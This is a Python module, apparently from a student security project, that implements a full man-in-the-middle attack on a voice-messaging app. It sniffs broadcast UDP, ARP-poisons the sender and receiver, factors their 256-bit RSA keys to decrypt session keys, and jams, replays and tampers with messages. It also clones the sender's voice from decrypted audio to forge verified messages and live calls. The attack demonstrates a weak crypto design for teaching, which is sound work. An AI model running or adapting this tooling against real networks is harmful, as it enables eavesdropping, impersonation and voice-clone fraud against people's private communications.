"""
mitm_core.py (project v2) - the Man-In-The-Middle on the broadcast channel.

The MITM no longer sits in the route. It just listens on the shared UDP voice
channel, so it receives every broadcast - like any other device on the hotspot.
It can also broadcast its own frames to forge messages.

What it can do:
  * SNIFF every full-mode message off the broadcast channel.
  * BREAK full mode by FACTORING the receiver's weak 256-bit RSA (yafu), which
    unwraps the DES+AES session keys and decrypts the recording - so it also
    obtains a sample of the sender's voice, accumulated into a rolling per-sender
    voice profile (more cracked messages -> a longer, cleaner clone reference).
  * FORGE as the sender: a typed sentence spoken in a mimic of the sender's voice
    (voice_mimic.py), re-sealed in full mode. It must sign with its own key, so
    the receiver can play it but flags it TAMPERED (unless the sender's key is
    also factored).
  * TAMPER with and REPLAY a captured message.
"""

from __future__ import annotations

import concurrent.futures as cf
import threading
import time
import uuid
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path
from typing import Callable, Optional

from Crypto.PublicKey import RSA
from Crypto.Util.number import inverse

import analysis
import audio_io
import crypto_layers as cl
import factoring
import live_call
import net
import stt
import voice_mimic
from peer_core import safe_name

# Rolling voice-reference window per sender. XTTS clones zero-shot from a reference clip, and a
# longer, cleaner reference clones better (~3 s is rough, 10-30 s is good). The MITM accumulates the
# voice it recovers from every cracked message (and, once live streaming lands, from stream frames)
# up to this many seconds, keeping the most recent.
REF_MAX_SECONDS = 30.0

# How much decrypted call audio to gather before folding it into the voice profile. Flushing in
# ~2 s batches (not per 30 ms frame) keeps the per-frame audio path cheap.
VOICE_FLUSH_SECONDS = 2.0


@dataclass
class Intercept:
    index: int
    time: str
    src: str
    header: dict
    parts: list
    note: str = ""
    recovered_audio: bytes | None = None

    @property
    def mode(self) -> str:
        return self.header.get("mode", "full")

    @property
    def ciphertext(self) -> bytes:
        return self.parts[1]

    @property
    def label(self) -> str:
        h = self.header
        return f"{h.get('from', '?')} -> {h.get('to', '?')} [{self.mode}]"


class MitmChannel:
    def __init__(self, port: int = net.BROADCAST_PORT, data_root: str | Path = cl.DATA_HOME,
                 log=None, on_intercept=None, broadcast_addr: str = "255.255.255.255",
                 receiver_ip: str = "", call_autoplay: bool = True):
        self.dir = Path(data_root) / "_mitm"
        self.dir.mkdir(parents=True, exist_ok=True)
        self.log = log or (lambda msg, level="info": print(f"[MITM] {msg}"))
        self.on_intercept = on_intercept or (lambda icpt: None)
        self.broadcast_addr = broadcast_addr
        self.receiver_ip = receiver_ip
        self.attacker_key = cl.load_or_create_identity(self.dir / "attacker_private_key.pem")
        self._sender_keys: dict[str, "RSA.RsaKey"] = {}   # sender name -> their FACTORED private key
        self._voice_refs: dict[str, list[bytes]] = {}     # sender name -> rolling recovered-voice clips
        self.intercepts: list[Intercept] = []
        self.block_enabled = False          # "jam": corrupt real messages on the channel
        self._jammed: set[bytes] = set()     # message ids already being jammed
        self._captured: set[bytes] = set()   # jammed ids already shown as an intercept
        self._capture: dict[bytes, dict] = {}   # real chunks of a message being jammed
        self._own_mids: set[bytes] = set()   # ids the MITM broadcast itself (never jam those)
        self._on_send_progress: Optional[Callable[[int, int], None]] = None   # UI send meter
        # Bind the sniffer to the wildcard address (""), NOT this laptop's specific LAN
        # IP. On Windows a socket bound to a specific unicast IP does not receive limited
        # broadcast (255.255.255.255), and broadcast is the ONLY copy a separate-device
        # sniffer ever sees: the sender's unicast fallback is addressed to the receiver,
        # never to the MITM. The earlier specific-IP bind (so a receiver sharing the
        # MITM's laptop could still get the message via a loopback relay) made the MITM
        # deaf on a 3-machine setup - it captured no voice traffic at all.
        # shortcut: this drops the co-located (receiver + MITM on one laptop) relay; the
        # real demo is three separate machines. To share one laptop, put the receiver on
        # a second machine, or add a loopback relay on its own dedicated UDP port.
        self.listener = net.BroadcastListener(
            port, self._on_frame, on_error=lambda exc: self.log(f"Channel error: {exc}", "warn"),
            addr="", on_chunk=self._on_chunk)
        self._arp = None                     # ArpSpoofer, for a hotspot that drops broadcast
        self.call = CallInterceptor(self, call_autoplay)   # passive live-call interception (3.2 Phase B1)
        self.call_block = False              # jam the real live call (3.2 Phase B2, in-path via ARP)
        self._forger = None                  # CallForger, while actively forging the live call
        self._forge_stop = None
        self._forge_worker = None

    @property
    def port(self) -> int:
        return self.listener.port

    def start_arp_spoof(self, sender_ip: str, receiver_ip: str) -> None:
        """Intercept on a switched network that drops broadcast: poison the sender's and
        receiver's ARP so their traffic flows through us, and feed the captured voice into
        the same intercept pipeline the broadcast sniffer uses. Needs npcap + admin."""
        import arp_spoof
        self.stop_arp_spoof()
        self._arp = arp_spoof.ArpSpoofer(sender_ip, receiver_ip, self.listener.port,
                                         on_payload=self.listener.inject, log=self.log,
                                         is_blocking=lambda: self.block_enabled,
                                         call_is_blocking=lambda: self.call_block)
        self._arp.start()
        self.receiver_ip = receiver_ip       # so forge/tamper also unicast there

    def stop_arp_spoof(self) -> None:
        if self._arp is not None:
            self._arp.stop()
            self._arp = None

    @property
    def arp_running(self) -> bool:
        """True while ARP-spoof is active - required to actually drop the real sender's frames."""
        return self._arp is not None

    def arp_sweep(self) -> list:
        """Live-host ARP sweep so the user can pick the sender/receiver to spoof. Returns
        [(ip, mac)], or [] if scapy/npcap/admin is missing (logged with a hint)."""
        import arp_spoof
        try:
            return arp_spoof.sweep_hosts()
        except Exception as exc:
            self.log(f"ARP sweep failed ({exc}); needs npcap + admin, or type the sender IP.", "warn")
            return []

    def start(self) -> None:
        self.listener.start()
        self.call.start()                    # also sniff the live-call channel (UDP CALL_PORT)
        self.log(f"Sniffing the voice channel on UDP {self.port} and the live call on UDP "
                 f"{net.CALL_PORT}  (my IPs: {', '.join(net.all_ipv4())})", "ok")

    def stop(self) -> None:
        self.stop_forge_live()
        self.stop_arp_spoof()
        self.listener.stop()
        self.call.stop()

    def set_block(self, enabled: bool) -> None:
        """Turn the channel 'jam' on or off. When on, each new message from
        someone else is corrupted so the receiver cannot read it."""
        self.block_enabled = enabled
        if not enabled:
            # Only clear the sets here (GUI thread). _capture is a dict the listener
            # thread iterates in _drop_stale_captures; clearing it here could raise
            # "dict changed size during iteration". The listener ages it out instead.
            self._jammed.clear()
            self._captured.clear()
        self.log(f"Block delivery (jam) {'ON - real messages will be corrupted on the channel' if enabled else 'OFF'}.",
                 "bad" if enabled else "info")

    # --------------------------------------------------------- blocking (jam)
    def _on_chunk(self, mid: bytes, n: int, index: int, payload: bytes, src) -> bool:
        """Runs for every datagram before reassembly. Returns True to drop it.

        The MITM is on the same channel it attacks, so its OWN broadcasts (forged,
        tampered or replayed) echo back to this listener. We drop those first: the
        MITM must not list its own message as an 'intercepted' one, and must never
        jam its own traffic. The real receiver is a different machine and still
        gets the frame.

        While blocking, the MITM floods garbage (so the receiver gets corruption)
        but still CAPTURES the real chunks for itself: its own garbage carries
        JAM_TAG, so it keeps the untagged real chunks and shows the message as an
        intercept it can decrypt - before the receiver can use it."""
        if mid in self._own_mids:
            return True                      # my own broadcast echo: ignore it entirely
        if not self.block_enabled:
            return False                     # not jamming: let the chunk reassemble and intercept
        if payload[:len(net.JAM_TAG)] == net.JAM_TAG:
            return True                      # my own garbage echo: drop, never capture
        if mid in self._captured:
            return True                      # already captured + shown this message
        if mid not in self._jammed:          # first real chunk: start jamming the receiver
            self._jammed.add(mid)
            self.log(f"BLOCK: jamming message {mid.hex()[:8]} ({n} chunks) from the receiver, "
                     f"and capturing it for myself ...", "bad")
            threading.Thread(target=net.flood_garbage, args=(mid, n),
                             kwargs={"port": self.port, "addr": self.broadcast_addr}, daemon=True).start()
        cap = self._capture.setdefault(mid, {"chunks": {}, "t": time.time()})
        cap["chunks"][index] = payload
        if len(cap["chunks"]) == n:          # I now have the whole real message
            self._capture.pop(mid, None)
            self._captured.add(mid)
            blob = b"".join(cap["chunks"][i] for i in range(n))
            try:
                header, parts = net.parse_frame_bytes(blob)
                self._add_intercept(header, parts, src, note="BLOCKED (jammed; receiver gets static)")
                self.log("  Captured the whole message before the receiver could use it - "
                         "select it and Listen / Cryptanalyse.", "bad")
            except Exception as exc:
                self.log(f"  Captured a jammed message but could not parse it: {exc}", "warn")
        self._drop_stale_captures()
        return True

    def _drop_stale_captures(self) -> None:
        now = time.time()
        for mid in [m for m, c in self._capture.items() if now - c["t"] > 20.0]:
            self._capture.pop(mid, None)

    # ----------------------------------------------------- network discovery
    def discover_receivers(self, port: int = net.DEFAULT_PEER_PORT, timeout: float = 0.25):
        """Scan this laptop's subnet(s) for a running key-exchange service (the
        receiver). Returns [{ip, name, fingerprint}] for every host that answers."""
        mine = set(net.all_ipv4()) | {"127.0.0.1"}
        candidates, seen = [], set()
        for ip in net.all_ipv4():
            if ip.count(".") == 3:
                prefix = ip.rsplit(".", 1)[0]
                for host in range(1, 255):
                    c = f"{prefix}.{host}"
                    if c not in seen:
                        seen.add(c)
                        candidates.append(c)
        self.log(f"Scanning {len(candidates)} addresses on TCP {port} for the receiver ...", "step")

        def probe(ip):
            if ip in mine:
                return None
            try:
                resp, _ = net.request(ip, port, {"type": "pubkey_request"}, timeout=timeout)
                if resp.get("type") == "pubkey":
                    return {"ip": ip, "name": resp.get("name", "?"),
                            "fingerprint": resp.get("fingerprint", "")}
            except Exception:
                return None
            return None

        found, seen_fp = [], set()
        with cf.ThreadPoolExecutor(max_workers=64) as ex:
            for r in ex.map(probe, candidates):
                if r and r["fingerprint"] not in seen_fp:   # one entry per host (ignore IP aliases)
                    seen_fp.add(r["fingerprint"])
                    found.append(r)
                    self.log(f"  FOUND receiver '{r['name']}' at {r['ip']}  (fingerprint {r['fingerprint']})", "bad")
        if not found:
            self.log("  No receiver answered. Is it started, and on this subnet?", "warn")
        return found

    # ------------------------------------------------------------- sniffing
    def _add_intercept(self, header: dict, parts: list, addr, note: str = "") -> Intercept:
        icpt = Intercept(len(self.intercepts), datetime.now().strftime("%H:%M:%S"),
                         addr[0] if addr else "?", dict(header), list(parts), note=note)
        self.intercepts.append(icpt)
        self._report(icpt)
        self.on_intercept(icpt)
        return icpt

    def _on_frame(self, header: dict, parts: list, addr):
        if header.get("type") != "voice":
            return
        self._add_intercept(header, parts, addr)

    def _report(self, icpt: Intercept) -> None:
        ct = icpt.ciphertext
        self.log(f"INTERCEPTED #{icpt.index}: {icpt.label}, msg "
                 f"{str(icpt.header.get('msg_id'))[:8]}, {len(ct):,} B", "step")
        self.log(f"  Full mode. Entropy {analysis.shannon_entropy(ct):.3f} bits/byte "
                 f"(8 = random), chi-square {analysis.chi_square_uniform(ct):,.0f}, "
                 f"WAV markers: {analysis.find_plaintext_markers(ct) or 'none'}", "info")

    # --------------------------------------------------------------- forgery
    def _broadcast_own(self, header: dict, parts: list):
        """Broadcast a frame the MITM made, and remember its id so our own jam
        (if blocking is on) never corrupts our own forgery. The id is registered
        BEFORE sending, because the frame echoes back to our listener at once.
        Also unicast to the receiver's IP (when known) so a forgery arrives even
        on networks that block broadcast, exactly like a real sender does now."""
        mid = uuid.uuid4().bytes
        self._own_mids.add(mid)
        unicast = [self.receiver_ip] if self.receiver_ip else []
        return net.broadcast_frame(header, parts, port=self.port, addr=self.broadcast_addr,
                                   mid=mid, unicast=unicast, on_progress=self._on_send_progress)

    def _fetch_pubkey(self, ip: str):
        """Fetch a peer's public key over the TCP key-exchange port (pubkey_request is open -
        'public keys are public'). Used for the receiver (to wrap keys / to factor for reading)
        and for the sender (to factor for impersonation)."""
        if not ip:
            raise RuntimeError("no IP to fetch a public key from")
        try:
            resp, parts = net.request(ip, net.DEFAULT_PEER_PORT, {"type": "pubkey_request"}, timeout=15)
        except OSError as exc:        # refused/unreachable: name the fix, not a raw WinError 10061
            raise RuntimeError(
                f"Could not reach a CS401 key-exchange server at {ip}:{net.DEFAULT_PEER_PORT} ({exc}). "
                f"Check that IP is the sender's/receiver's real address, that their app is running, and "
                f"that TCP {net.DEFAULT_PEER_PORT} is open there (run ALLOW_FIREWALL.bat on that laptop)."
            ) from exc
        if not parts:
            raise RuntimeError(f"could not fetch the public key from {ip} ({resp.get('type')})")
        return RSA.import_key(parts[0])

    def _fetch_receiver_pubkey(self):
        """The receiver's public key (full-mode forging/tampering wraps keys with it)."""
        if not self.receiver_ip:
            raise RuntimeError("set the receiver's IP so the MITM can fetch its public key")
        return self._fetch_pubkey(self.receiver_ip)

    def _factor_private(self, pub):
        """Factor a 256-bit RSA public key into its private key (yafu native sieve, seconds)."""
        n, e = int(pub.n), int(pub.e)
        p, q = factoring.factor_semiprime(n)
        d = inverse(e, (p - 1) * (q - 1))
        try:
            return RSA.construct((n, e, d, p, q))
        except ValueError:
            return RSA.construct((n, e, d, q, p))         # pycryptodome is picky about p vs q order

    # ------------------------------------------------- rolling voice reference
    def add_voice_reference(self, sender: str, audio: bytes) -> float:
        """Add a clip of a sender's recovered voice to their rolling reference, dropping the oldest
        while the total exceeds REF_MAX_SECONDS. Called for every cracked message (and later for live
        stream frames). Returns the new total reference length in seconds."""
        name = safe_name(sender)
        clips = self._voice_refs.setdefault(name, [])
        try:
            if audio_io.wav_info(audio)["seconds"] <= 0:
                return self.reference_seconds(name)
        except Exception:
            return self.reference_seconds(name)
        clips.append(audio)
        while len(clips) > 1 and self.reference_seconds(name) > REF_MAX_SECONDS:
            clips.pop(0)                                   # drop the oldest; keep the most recent voice
        return self.reference_seconds(name)

    def reference_seconds(self, sender: str) -> float:
        """Total seconds of a sender's accumulated voice reference (0 if none)."""
        total = 0.0
        for c in self._voice_refs.get(safe_name(sender), []):
            try:
                total += audio_io.wav_info(c)["seconds"]
            except Exception:
                pass
        return total

    def reference_for(self, sender: str) -> bytes | None:
        """The sender's accumulated voice as one WAV (None if nothing captured yet). A single clip is
        returned as-is; several are concatenated so XTTS clones from a longer, cleaner reference. Falls
        back to the saved voice profile on disk, so a forge can clone even before this run captured any
        live audio (or after the sender fell silent)."""
        name = safe_name(sender)
        clips = self._voice_refs.get(name)
        if not clips:
            saved = self.dir / f"voice_{name}.wav"
            if saved.exists():
                try:
                    return saved.read_bytes()
                except Exception:
                    return None
            return None
        return clips[0] if len(clips) == 1 else audio_io.concat_wavs(clips)

    def save_voice_profile(self, sender: str, pcm: bytes) -> Path:
        """Persist the captured decrypted call audio for a sender to a WAV in the MITM folder, so there
        is a saved copy of the intercepted voice that the forge can reuse (reference_for falls back to it,
        so the clone works even across a restart or after the sender stops talking)."""
        path = self.dir / f"voice_{safe_name(sender)}.wav"
        path.write_bytes(audio_io.pcm_to_wav(pcm, audio_io.CALL_RATE))
        return path

    def _send_full_as_sender(self, icpt: "Intercept", audio: bytes, impersonate: bool = True) -> bool:
        """Seal `audio` as a full-mode message that CLAIMS to be from icpt's sender: wrapped with
        the receiver's REAL public key (so the receiver can unwrap and play it). It is signed with
        the SENDER's FACTORED private key when we have it and `impersonate` is set - then the
        receiver accepts it as genuine (VERIFIED). Otherwise it is signed with the MITM's OWN key,
        so the signature will not match the sender's pinned key and the receiver flags it TAMPERED.
        Returns True iff it was signed as the sender. Shared by the full-mode forge and the tamper."""
        receiver_pub = self._fetch_receiver_pubkey()
        sender = safe_name(icpt.header.get("from", ""))
        sign_key = self._sender_keys.get(sender) if impersonate else None
        as_sender = sign_key is not None
        meta = {k: icpt.header.get(k) for k in cl.SIGNED_FIELDS}
        meta["msg_id"] = uuid.uuid4().hex
        sealed = cl.seal(audio, meta, receiver_pub, sign_key or self.attacker_key,
                         log=lambda m, lvl="info": self.log("  [full] " + m, "dim"))
        header = {"type": "voice", "mode": "full", **meta, "digest": sealed.digest_hex,
                  "src_ip": icpt.src}          # claim to come from the sender's IP
        self._broadcast_own(header, [sealed.enc_keys, sealed.ciphertext, sealed.signature])
        return as_sender

    def forge_ai_voice(self, index: int, text: str, voice_index: int = 0):
        """Mimic the sender's voice saying `text`, then send it as the sender (full mode).

        The MITM needs a sample of the sender's voice, which it gets by breaking the
        intercepted full-mode message (Factor RSA-256). The synthesized clip is then
        re-sealed with the receiver's REAL public key but signed with the MITM's OWN
        key, so the receiver can play it yet flags it TAMPERED."""
        icpt = self.intercepts[index]
        if not icpt.recovered_audio:
            raise RuntimeError("break this message first (Factor RSA-256 & decrypt) so the MITM "
                               "has a sample of the sender's voice to clone")
        engine = "Coqui XTTS v2 clone" if voice_mimic.xtts_available() else "pyttsx3 simulation"
        sender = icpt.header.get("from", "")
        reference = self.reference_for(sender) or icpt.recovered_audio
        self.log(f"Synthesising '{text[:40]}...' in a mimic of '{sender}'s voice ({engine}), cloning "
                 f"from {self.reference_seconds(sender):.1f}s of captured voice ...", "step")
        try:
            fake = voice_mimic.mimic(text, reference_wav=reference,
                                     voice_index=voice_index, log=self.log)
            self.log(f"  Voice engine used: {voice_mimic.LAST_ENGINE}", "dim")
        except Exception as exc:
            self.log(f"  Voice synthesis unavailable ({exc}); using a plain siren tone.", "warn")
            fake = audio_io.make_tone(seconds=4, freqs=(900.0, 600.0))
        path = self.dir / f"forged_ai_{index}.wav"
        path.write_bytes(fake)
        self.log(f"ACTIVE ATTACK: sending a forged full-mode message as '{icpt.header.get('from')}' "
                 f"with the cloned voice.", "bad")
        as_sender = self._send_full_as_sender(icpt, fake)
        if as_sender:
            self.log("  Signed with the SENDER's FACTORED key - the receiver verifies it against the "
                     "pinned key and accepts it as genuine (VERIFIED). An undetectable forgery.", "bad")
        else:
            self.log("  Signed with the MITM's OWN key - the receiver plays it but flags it TAMPERED. "
                     "Factor the sender's key to make it VERIFIED.", "warn")
        return str(path)

    def forge_full(self, index: int):
        """Full-mode forgery: re-send the RSA-broken recording AS the sender.

        The MITM has the real voice (from 'Factor RSA-256 & decrypt'), so it can put
        the genuine content back on the channel - but it must sign with its OWN key,
        so the receiver's signature check still flags it TAMPERED. This shows that
        breaking confidentiality (reading the message) does NOT break authenticity
        (impersonating the sender in full mode)."""
        icpt = self.intercepts[index]
        if icpt.mode != "full":
            raise RuntimeError("a full-mode voice message is required here")
        if not icpt.recovered_audio:
            raise RuntimeError("break this full-mode message first (Factor RSA-256 & decrypt) "
                               "so the forgery carries the real recovered audio")
        self.log(f"ACTIVE ATTACK: forging a full-mode message as '{icpt.header.get('from')}' "
                 f"with the RSA-broken audio", "bad")
        as_sender = self._send_full_as_sender(icpt, icpt.recovered_audio)
        if as_sender:
            self.log("  Signed with the SENDER's FACTORED key: the receiver accepts the genuine audio "
                     "as VERIFIED - a full impersonation.", "bad")
        else:
            self.log("  Signed with the MITM's OWN key, so it is flagged TAMPERED even though the audio "
                     "is genuine: breaking confidentiality does not break authenticity - unless the "
                     "sender's key is also factored.", "warn")

    def tamper_full(self, index: int, n_sections: int = 3) -> int:
        """Tamper with an intercepted FULL-mode message so the RECEIVER can hear what
        changed. We take the RSA-broken recording, replace a few sections with a
        bleep tone, re-seal it with the receiver's REAL public key (so it decrypts
        and plays) and sign with the MITM's OWN key (so the signature still fails).
        Unlike flipping ciphertext bytes - which only arrives as undecryptable
        static - this reaches the receiver PLAYABLE: they hear the bleeps over the
        altered sections and see the message marked TAMPERED."""
        icpt = self.intercepts[index]
        if icpt.mode != "full":
            raise RuntimeError("the tamper demo needs a full-mode voice message")
        if not icpt.recovered_audio:
            raise RuntimeError("break this full-mode message first (Factor RSA-256 & decrypt) "
                               "so the tamper can edit the real recovered audio")
        bleeped = audio_io.bleep_sections(icpt.recovered_audio, n_sections)
        path = self.dir / f"tampered_{index}.wav"
        path.write_bytes(bleeped)
        self.log(f"ACTIVE ATTACK: replaced {n_sections} section(s) of message "
                 f"{str(icpt.header.get('msg_id'))[:8]} with a bleep and re-sent it as "
                 f"'{icpt.header.get('from')}'. The receiver can play it (hearing the bleeps where "
                 f"it was altered) but the MITM's signature does not match the sender's key, so it "
                 f"is flagged TAMPERED.", "bad")
        self._send_full_as_sender(icpt, bleeped, impersonate=False)   # tamper is always the detected demo
        return n_sections

    def replay(self, index: int):
        icpt = self.intercepts[index]
        self._broadcast_own(icpt.header, icpt.parts)
        self.log(f"ACTIVE ATTACK: re-broadcast captured message #{index} "
                 f"({str(icpt.header.get('msg_id'))[:8]}) unchanged.", "bad")

    def try_rsa(self, index: int) -> str:
        icpt = self.intercepts[index]
        if icpt.mode != "full":
            return "No RSA key block to try in this message."
        try:
            cl.unwrap_keys(self.attacker_key, icpt.parts[0])
            return "Unexpected: the key block opened with the MITM's key."
        except (ValueError, TypeError) as exc:
            return (f"Unwrapping the {len(icpt.parts[0])}-byte RSA-256 key blocks with the "
                    f"MITM's own key FAILED ({exc}). The keys were wrapped with the "
                    f"receiver's public key - but a 256-bit RSA modulus is itself weak and can "
                    f"be FACTORED offline. Use 'Factor RSA-256 & decrypt' to actually break it.")

    def break_rsa(self, index: int) -> str:
        """Break a full-mode message by FACTORING the receiver's weak RSA.

        DES and AES are strong, but their session keys are sealed inside a 256-bit
        RSA block, and a 256-bit modulus is factorable. We fetch the receiver's
        public key, factor its modulus into p*q, rebuild the private key, unwrap
        the DES and AES session keys, and decrypt the voice. The factoring uses
        yafu (native, seconds for 256 bits); the caller still runs it in a
        background thread so the GUI stays responsive."""
        icpt = self.intercepts[index]
        if icpt.mode != "full":
            raise RuntimeError("a full-mode message is required to factor the RSA")
        pub = self._fetch_receiver_pubkey()
        self.log(f"Fetched the receiver's public key ({int(pub.n).bit_length()}-bit modulus). Factoring "
                 f"it with yafu (native sieve) - a 256-bit key falls in seconds ...", "step")
        priv = self._factor_private(pub)
        self.log("  FACTORED the modulus into p and q and rebuilt the receiver's private key.", "bad")
        des_key, aes_key = cl.unwrap_keys(priv, icpt.parts[0])
        self.log(f"  Unwrapped the session keys:  DES={des_key.hex()}  AES={aes_key.hex()}", "bad")
        audio = cl.des_decrypt(des_key, cl.aes_decrypt(aes_key, icpt.parts[1]))
        path = self.dir / f"rsa_broken_{index}.wav"
        path.write_bytes(audio)
        icpt.recovered_audio = audio
        icpt.note = "FULL MODE BROKEN (RSA factored)"
        secs = self.add_voice_reference(icpt.header.get("from", ""), audio)
        self.log(f"  Decrypted the full-mode voice and saved {path.name}. The 'unbreakable' "
                 f"DES+AES is wide open because its keys rode on a factorable 256-bit RSA.", "bad")
        self.log(f"  Added it to '{icpt.header.get('from')}'s voice profile: {secs:.1f}s captured so "
                 f"far - the more messages cracked, the better the voice clone.", "bad")
        return str(path)

    def factor_sender_key(self, index: int) -> str:
        """Factor the SENDER's 256-bit RSA key to recover their PRIVATE key, so the MITM can
        SIGN forgeries as the sender. The receiver then verifies against its pinned sender key
        and accepts the forgery as GENUINE (VERIFIED), not merely plays it as TAMPERED.

        This is the sharpest active attack and the counterpart to break_rsa: factoring the
        RECEIVER's key buys *reading*; factoring the SENDER's key buys *impersonation*. The
        sender's public key is fetched from its own key-exchange port (pubkey_request is open),
        at the source IP of the intercepted message. Returns the sender's name."""
        icpt = self.intercepts[index]
        if icpt.mode != "full":
            raise RuntimeError("a full-mode message is required to factor the sender's RSA")
        ip = str(icpt.header.get("src_ip") or icpt.src or "").strip()
        return self.factor_sender_key_ip(ip, icpt.header.get("from", ""))

    def factor_sender_key_ip(self, ip: str, name: str) -> str:
        """Factor the SENDER's 256-bit RSA (public key fetched from `ip`, where pubkey_request is open)
        to rebuild their PRIVATE key, so the MITM can sign AS the sender and the receiver accepts the
        forgery as VERIFIED. Shared by the message forge (factor_sender_key) and the live-call forge
        (B2, which has an IP but no message index). Returns the sender's safe name."""
        sender = safe_name(name)
        self.log(f"Fetching '{name}'s public key from {ip} to factor it (impersonation attack) ...",
                 "step")
        pub = self._fetch_pubkey(ip)
        self.log(f"  Got '{name}'s {int(pub.n).bit_length()}-bit key. Factoring with yafu - a 256-bit "
                 f"key falls in seconds ...", "step")
        self._sender_keys[sender] = self._factor_private(pub)
        self.log(f"  FACTORED '{name}'s key - forgeries are now SIGNED AS '{name}', so the receiver "
                 f"accepts them as genuine (VERIFIED), not TAMPERED.", "bad")
        return sender

    def can_impersonate(self, sender: str) -> bool:
        """True once the sender's private key has been factored (forgeries will VERIFY)."""
        return safe_name(sender) in self._sender_keys

    # ---------------------------------------- live-call active attack (3.2 B2)
    def forging(self) -> bool:
        return self._forger is not None

    def start_forge_live(self, sender_ip: str = "", sender_name: str = "") -> str:
        """Active attack: jam the real sender's live call and stream a forgery in the sender's voice,
        re-voicing the sender's OWN decrypted words. Needs the RECEIVER's key factored (so the call can
        be read + transcribed - 'Factor receiver RSA & listen' first) and the SENDER's key factored (to
        sign the rekeys as the sender). Returns the impersonated sender name.

        This is a DELAYED re-voicing, not a real-time swap: decrypt -> buffer a few seconds -> STT ->
        clone -> stream, so the forged call lags the real one."""
        if not self.call.broken:
            raise RuntimeError("Factor the receiver's RSA & listen first, so I can decrypt and "
                               "re-voice the call.")
        name = safe_name(sender_name or self.call.sender_name)
        ip = (sender_ip or self.call.sender_src or "").strip()
        if not name:
            raise RuntimeError("no live-call sender known yet")
        if name not in self._sender_keys:
            if not ip:
                raise RuntimeError("need the sender's IP to factor their key for impersonation")
            self.factor_sender_key_ip(ip, name)
        receiver_pub = self._fetch_receiver_pubkey()
        self._forger = CallForger(name, self._sender_keys[name], receiver_pub,
                                  receiver_ip=self.receiver_ip, broadcast_addr=self.broadcast_addr,
                                  log=self.log)
        self._forger.start()
        self.call_block = True                # drop the real sender's call frames (ARP in-path jam)
        if self._arp is None:                 # without ARP in-path there is nothing to drop
            self.log("WARNING: ARP-spoof is NOT running, so the real sender is NOT silenced - the "
                     "receiver will hear BOTH the real call and the forgery. Start ARP-spoof (on "
                     "separate devices) to drop the sender's frames.", "warn")
        self._forge_stop = threading.Event()
        self._forge_worker = threading.Thread(target=self._revoice_loop, daemon=True)
        self._forge_worker.start()
        self.log(f"FORGING the live call as '{name}': re-voicing {name}'s own words in a clone while "
                 f"the real sender is jammed. The receiver hears only this, marked VERIFIED.", "bad")
        return name

    def stop_forge_live(self) -> None:
        self.call_block = False
        if self._forge_stop is not None:
            self._forge_stop.set()
        if self._forger is not None:
            self._forger.stop()
            self._forger = None
        self.log("Stopped forging the live call; the real sender is no longer jammed.", "info")

    def speak_as_sender(self, text: str, voice_index: int = 0) -> None:
        """Put words in the sender's mouth: clone a typed sentence in the sender's CAPTURED voice and
        stream it into the forged live call - so the MITM can speak as the sender even while the real
        sender is silent. Needs an active live-call forge and some banked voice (listen to the call
        first, or a saved profile from a previous run)."""
        fg = self._forger
        if fg is None:
            raise RuntimeError("start the live-call forge first (Forge live call), then speak as the sender")
        text = (text or "").strip()
        if not text:
            raise RuntimeError("type something for the sender to say")
        ref = self.reference_for(fg.sender_name)
        if not ref:
            raise RuntimeError("no captured voice yet - 'Factor receiver RSA & listen' to the call first "
                               "so the MITM banks the sender's voice to clone")
        engine = "Coqui XTTS v2 clone" if voice_mimic.xtts_available() else "pyttsx3 simulation"
        self.log(f"Speaking as '{fg.sender_name}' in their captured voice ({engine}, "
                 f"{self.reference_seconds(fg.sender_name):.1f}s reference): '{text[:48]}'", "bad")
        fg.stream_clip(voice_mimic.mimic(text, reference_wav=ref, voice_index=voice_index, log=self.log))

    def _revoice_loop(self) -> None:
        seg_bytes = int(4.0 * audio_io.CALL_RATE) * 2      # re-voice in ~4 s segments (16 kHz int16)
        buf = b""
        while self._forge_stop is not None and not self._forge_stop.is_set():
            new = self.call.drain_pcm()                    # decrypted real audio since last read
            if new:
                buf += new                                 # the voice profile is banked by the interceptor
            if len(buf) >= seg_bytes:
                seg, buf = buf[:seg_bytes], buf[seg_bytes:]
                self._revoice_segment(seg)
            else:
                self._forge_stop.wait(0.3)
        if buf:
            self._revoice_segment(buf)

    def _revoice_segment(self, pcm: bytes) -> None:
        fg = self._forger                         # capture once: stop_forge_live may null it mid-segment
        if fg is None or len(pcm) < audio_io.FRAME_BYTES:
            return
        seg_wav = audio_io.pcm_to_wav(pcm, audio_io.CALL_RATE)
        ref = self.reference_for(fg.sender_name)  # the captured voice profile = the target voice
        # PRIMARY: direct voice conversion (FreeVC) - re-voice the sender's OWN words in their voice,
        # no transcription, keeps prosody. Needs a reference and coqui-tts (runs on CPU).
        if ref and voice_mimic.freevc_available():
            try:
                self.log(f"Re-voice: converting '{fg.sender_name}'s words into their voice "
                         f"(FreeVC, no transcription) ...", "bad")
                fg.stream_clip(voice_mimic.convert(seg_wav, ref, log=self.log))
                return
            except Exception as exc:
                self.log(f"FreeVC conversion failed ({exc}); falling back to transcribe + clone.", "warn")
        # FALLBACK: speech-to-text, then speak the text in the cloned voice (XTTS / pyttsx3).
        try:
            text = stt.transcribe(seg_wav).strip()
        except Exception as exc:
            self.log(f"Re-voice STT failed: {exc}", "warn")
            return
        if not text:
            return
        self.log(f"Re-voice: heard '{text[:48]}' - cloning in '{fg.sender_name}'s voice ...", "bad")
        try:
            fg.stream_clip(voice_mimic.mimic(text, reference_wav=ref, log=self.log))
        except Exception as exc:
            self.log(f"Re-voice clone/stream failed: {exc}", "warn")


class CallInterceptor:
    """Passive live-call interception (UPGRADE_PLAN 3.2.1). The MITM joins late, sniffs the live-call
    channel (UDP CALL_PORT), and captures the periodic signed rekey blocks. Once the user factors the
    RECEIVER's weak 256-bit RSA (yafu), it unwraps the per-epoch session keys and decrypts the live
    audio from that point on - the late joiner only misses audio before its first captured rekey.

    Reading needs ONLY the receiver's key: an eavesdropper does not verify the sender's signature, so
    it uses cl.unwrap_keys (not cl.open_rekey). Active forgery - which DOES need the sender's key - is
    Phase B2."""

    def __init__(self, chan: "MitmChannel", autoplay: bool = True):
        self.chan = chan
        self.autoplay = autoplay              # False in tests so no audio device is opened
        self.player = audio_io.JitterPlayer()
        self._wrapped: dict[int, bytes] = {}      # epoch -> captured RSA-wrapped session keys
        self._keys: dict[int, tuple] = {}         # epoch -> (des, aes, mac) once factored
        self._receiver_priv = None                # receiver private key, after factoring
        self._pcm: list[bytes] = []               # decrypted audio in arrival order, for saving
        self._cipher = bytearray()                # a capped sample of RAW frame ciphertext (for proof)
